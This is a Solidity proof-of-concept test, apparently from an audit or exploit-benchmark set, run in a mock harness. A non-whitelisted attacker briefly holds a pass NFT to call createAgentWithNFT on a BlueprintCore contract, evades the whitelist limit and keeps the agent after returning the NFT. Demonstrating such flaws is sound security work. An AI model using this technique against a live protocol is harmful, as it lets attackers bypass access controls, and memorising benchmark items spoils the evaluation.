// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // setup: NFT pass contract used for agent creation
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xB0B); // legitimate NFT holder / whitelisted-style user
        address attacker = vm.addr(0xAB1DE); // non-whitelisted attacker
        uint256 tokenId = 1;

        // victim holds a pass NFT
        nft.mint(victim, tokenId);

        _victim(victim);
        _attacker(attacker);

        // attacker only temporarily holds an NFT (flash-loan / borrow style):
        // the mock cannot transfer, so the "lender" mints the pass to the attacker for this block
        nft.mint(attacker, tokenId);
        assertEq(nft.ownerOf(tokenId), attacker, "attacker should temporarily hold NFT");

        // attacker is NOT whitelisted
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 0, "attacker should not be whitelisted");

        // forbidden action: non-whitelisted user creates an agent via createAgentWithNFT
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (projectId, "cHJvcG9zYWw=", dummyAddress, "app.crestal.network", tokenId)
        );
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-whitelisted user could not create agent");

        // recompute the requestID the same way the protocol does
        bytes32 reqID = keccak256(
            abi.encodePacked(block.timestamp, attacker, "cHJvcG9zYWw=", block.chainid, projectId, uint256(0))
        );

        // agent/deployment was actually created for the attacker
        (uint8 status, address worker) = blueprint.requestDeploymentStatus(reqID);
        assertGt(uint256(status), 0, "no deployment request created for attacker");
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "NFT not marked as used"); // Status.Pickup

        // whitelist accounting untouched: one-agent-per-whitelisted-user limit bypassed
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 0, "whitelist status should still be Init");

        // attacker gives the NFT back (ownership leaves the attacker), agent persists
        nft.mint(victim, tokenId);
        assertEq(nft.ownerOf(tokenId), victim, "NFT returned to holder");
        (uint8 statusAfter,) = blueprint.requestDeploymentStatus(reqID);
        assertGt(uint256(statusAfter), 0, "agent should persist after temporary NFT ownership ends");
    }
}
